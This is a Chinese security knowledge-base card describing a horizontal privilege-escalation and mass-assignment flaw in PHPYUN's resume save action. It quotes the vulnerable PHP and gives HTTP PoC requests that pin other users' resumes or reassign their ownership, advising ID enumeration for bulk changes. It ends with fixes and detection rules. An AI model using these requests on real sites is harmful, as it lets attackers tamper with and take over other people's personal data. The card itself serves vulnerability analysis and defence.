---
id: web-generic-auth-phpyun-resume-update-once-idor-mass-assignment
title: PHPYUN 人才系统简历更新 update_once 只按 id 定位且接收整个 POST：任意会员可改他人简历字段（置顶/改归属）
type: scenario
domain: web
path: web/generic/auth
technique: phpyun-resume-update-once-idor-mass-assignment
tags:
- php
- cms
- phpyun
- idor
- mass-assignment
- horizontal-privilege-escalation
- authorization
- logic-flaw
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1010
  verified_at: '2026-12-09T21:59:57+08:00'
  notes: 已对照原文与图01-06核对：expectq save_action 将 unset(eid/submit/doc) 后的整个 POST 传入 update_once(resume_expect,$_POST,[id=>$eid])、update_once 按 dbstruct.cache.php 字段白名单拼 SET、WHERE 仅 id 无 uid、DB_update_all 拼接 UPDATE，图03 追加 top/topdate 更新成功并置顶（图04 列表置顶标）、图05/06 追加 uid=2 后 id=3 归属由 1 变 2，均属实。未验证点：原文未标注 PHPYUN 版本号（affected_versions 省略），resume_doc 更新带 uid 条件不越权，卡片亦未将其列为漏洞。
url: /docs/web/generic/auth/web-generic-auth-phpyun-resume-update-once-idor-mass-assignment/
draft: false
kb_aliases:
- PHPYUN 简历越权
- update_once 任意字段更新
- resume_expect 越权修改
- eid 越权修改简历
- 简历置顶越权
- 简历归属 uid 篡改
---

## 一句话结论

PHPYUN 人才系统会员中心的简历保存 `save_action()` 把整个 `$_POST` 交给 `update_once("resume_expect", $_POST, array("id"=>$eid))`：`update_once` 只按「键是否为表字段」过滤后逐字段拼接 `SET`，而 `WHERE` 仅用 `id=$eid`、没有当前登录会员 `uid` 的归属校验，于是登录任意会员账号、把目标简历的 `eid` 和任意表字段（`top`、`topdate`、`uid` 等）一起提交，即可修改他人简历（置顶、改归属等）。

## 原理

- 入口（`/member/user/model/expectq.class.php` 的 `save_action()`）：
  ```php
  if($_POST['submit']){
      $_POST=$this->post_trim($_POST);
      $eid=(int)$_POST['eid'];
      $data['doc']=str_replace("&","&",$_POST['doc']);
      $_POST['lastupdate']=mktime();
      $_POST['integrity']=100;
      unset($_POST['eid']); unset($_POST['submit']); unset($_POST['doc']);
      if(!$eid){ ... } else {
          $_POST['height_status']='0';
          $this->obj->update_once("resume_expect",$_POST,array("id"=>$eid));
          $nid=$this->obj->update_once("resume_doc",$data,array("uid"=>$this->uid,"eid"=>$eid));
          ...
  ```
  除了移除 `eid`/`submit`/`doc` 三个键，其余 **全部 POST 字段** 原样作为 `$data` 进入更新；目标记录只由请求中的 `eid` 决定，代码没有把 `$this->uid`（当前会话会员）加入 `WHERE`。
- 通用更新方法（`update_once($table,$data,$w)`）：
  ```php
  include(PLUS_PATH.'dbstruct.cache.php');
  $TableFullName=$this->def.$table;
  if(is_array($$TableFullName)){ $fields=array_keys($$TableFullName); }
  foreach($data as $key=>$v){
      if(in_array($key,$fields)){
          $v = $this->FilterStr($v);
          $value[]="`".$key."`='".$this->db->escape_string($v)."'";
      }
  }
  foreach($w as $key=>$v){
      if(in_array($key,$fields)){ ... $where[]="`".$key."`='".$this->db->escape_string($v)."'"; }
  }
  $where=@implode(" and ",$where);
  return $this->DB_update_all($table,$value,$where);
  ```
  它用 `dbstruct.cache.php` 中该表的字段清单做「白名单」：只要键在表结构里就拼进 `SET`，因此**表内任意字段都可被请求控制**（`top`、`topdate`、`uid` 等敏感字段都不例外），这属于典型的 mass assignment；`WHERE` 部分也同样只来自调用方传入的数组，本例只有 `id`。
- 最终 SQL（`DB_update_all`）：`UPDATE phpyun_resume_expect SET <可控字段列表> WHERE id = $eid`——没有 `uid = 当前会员` 条件，构成水平越权（IDOR）：知道/枚举简历 ID（`eid`）即可改他人数据。
- 为什么成立：开发者把 `update_once` 当作「安全的字段白名单更新」使用，白名单只保证不写入未知列，并不保证「这些列是当前用户有权改的」；同时 `save_action` 复用了整个 `$_POST`，把表单之外的字段也带进了更新。
- 危害：任意会员简历可被篡改（姓名、求职意向等）、可被强制置顶（`top`/`topdate` 影响人才列表排序与曝光）、可修改 `uid` 把他人简历归属到自己名下（数据归属与后续操作权限转移），属于对个人数据的完整性与归属破坏。

## 触发条件

- 目标为存在该 `save_action`/`update_once` 逻辑的 PHPYUN 人才系统版本（原文未标注具体版本号）。
- 攻击者注册并登录任意会员账号，能访问简历（求职意向）保存接口 `index.php?c=expectq&act=save`。
- 请求为 POST 且含 `submit`；`eid` 为目标简历 ID（自增、易枚举）。
- 全局过滤（`db.safety.php`、`360webscan.php`）只处理 XSS/SQL 关键字，不校验字段级权限，不影响本逻辑漏洞。

## 利用步骤

1. 注册/登录一个普通会员，进入「我的简历 → 求职意向」等触发 `expectq&act=save` 的页面，填写并保存一次，抓取正常请求（形如 `uid=1&eid=3&submit=123&...`）。
2. 在请求体中追加表字段参数，例如置顶：`top=1&topdate=<未来时间戳>`，提交后响应「更新成功」。
3. 打开人才简历列表/后台查看，目标 `eid` 对应简历出现「置顶」标识（原文图 02→04）。
4. 更改归属：在请求体中追加 `uid=<自己的会员 id>`，提交后数据库中该简历行的 `uid` 变为攻击者（原文 id=3 的 `uid` 由 1 改为 2）。
5. 可继续提交其他表字段（如简历状态、更新时间等）做进一步篡改；`eid` 可遍历以批量修改。

## PoC

置顶他人简历（原文抓包，`uid=1` 为表单自带的当前会员字段，追加 `top`/`topdate`）：

```http
POST /shenji/phpyun/member/index.php?c=expectq&act=save HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<会员会话>; ...

uid=1&eid=3&submit=123&top=1&topdate=1525688349
```

越权改归属（在正常字段后追加 `uid=2`，PHP 对重复键取最后一个值）：

```http
POST /shenji/phpyun/member/index.php?c=expectq&act=save HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<会员会话>; ...

uid=1&eid=3&submit=123&top=1&topdate=1525688349&uid=2
```

最终执行：

```sql
UPDATE phpyun_resume_expect SET `top`='1',`topdate`='1525688349',`uid`='2',... WHERE id = 3
```

原文实测：置顶后人才列表出现「置顶」标记；追加 `uid=2` 后数据库中 id=3 的简历归属变为会员 2。

## 变体与关联

- 变体：`$eid` 为 `(int)` 强转，不能注入，但可遍历；所有在 `dbstruct.cache.php` 中存在的列都可作为参数提交，字段集合取决于目标版本表结构。
- 关联：[[web-generic-auth-jizhicms-userinfo-release-mass-assignment]]（同类「整包 POST 直写」的 mass assignment，但目标是自己的积分/文章属性）；[[web-generic-auth-newbeemall-updateinfo-userid-idor]]（同类资料更新缺少归属校验，但目标由请求 userId 选择）；本卡是「他人记录 + 全字段」的组合。
- 边界：若 `save_action` 把 `uid` 加入 WHERE 或对可提交字段做用户级白名单，则失效；`update_once` 的表字段白名单只能阻止写未知列，不能阻止写敏感列。

## 检测与防御

- 根治：更新简历时 `WHERE` 必须带当前会话会员 `uid`（`... where id=$eid and uid=$this->uid`），或先查出记录校验归属；`save_action` 只接收表单白名单字段（unset 多余键），并对 `top/topdate/uid/status` 等运营/归属字段做服务端权限判断。
- 加固：`update_once` 增加「调用方可写字段」参数，敏感字段默认拒绝；`eid` 使用不可枚举标识或校验归属；对批量/高频简历更新做审计与限速。
- 检测：`index.php?c=expectq&act=save` 请求体出现表单之外的表字段（`top`、`topdate`、`uid`、`height_status` 等）；同一会员会话短时间内提交多个不同 `eid`；后台出现简历归属突变或异常置顶。
